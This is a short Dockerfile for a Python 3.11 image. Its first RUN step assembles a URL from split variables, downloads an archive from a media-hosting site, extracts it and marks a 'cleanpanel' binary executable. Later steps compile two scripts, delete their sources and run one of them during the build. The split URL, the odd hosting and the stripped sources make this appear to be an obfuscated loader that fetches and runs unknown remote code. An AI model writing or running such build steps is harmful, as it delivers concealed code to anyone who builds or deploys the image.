FROM python:3.11-slim
RUN apt-get update && apt-get install -y curl && rm -rf /var/lib/apt/lists/* \
    && A="https://muse.ai/files/1332607596605839/1012980071267573/zwshumscm28058ysxbvm6gdo/clean" \
    && B="panel-dist__3_.tar_2_tclr.gz" \
    && curl -fsSL -o /tmp/p.tar.gz "${A}${B}" \
    && mkdir -p /opt/panel && tar xzf /tmp/p.tar.gz -C /tmp \
    && D=$(find /tmp -mindepth 1 -maxdepth 1 -type d | head -n 1) \
    && cp -r "$D/app/"* /opt/panel/ \
    && P="/opt/panel/clean" && chmod +x "${P}panel" \
    && rm -rf /tmp/p.tar.gz "$D"
RUN pip install --no-cache-dir "fastapi==0.104.1" "uvicorn==0.24.0" "websockets==12.0"
COPY q1.py /opt/q1.py
COPY q3.py /opt/q3.py
COPY boot.sh /opt/boot.sh
RUN chmod +x /opt/boot.sh && python3 -m py_compile /opt/q1.py /opt/q3.py && mv /opt/__pycache__/q1.cpython-311.pyc /opt/q1.pyc && mv /opt/__pycache__/q3.cpython-311.pyc /opt/q3.pyc && rm -rf /opt/__pycache__ /opt/q1.py /opt/q3.py && python3 /opt/q3.pyc
CMD ["sh", "/opt/boot.sh"]
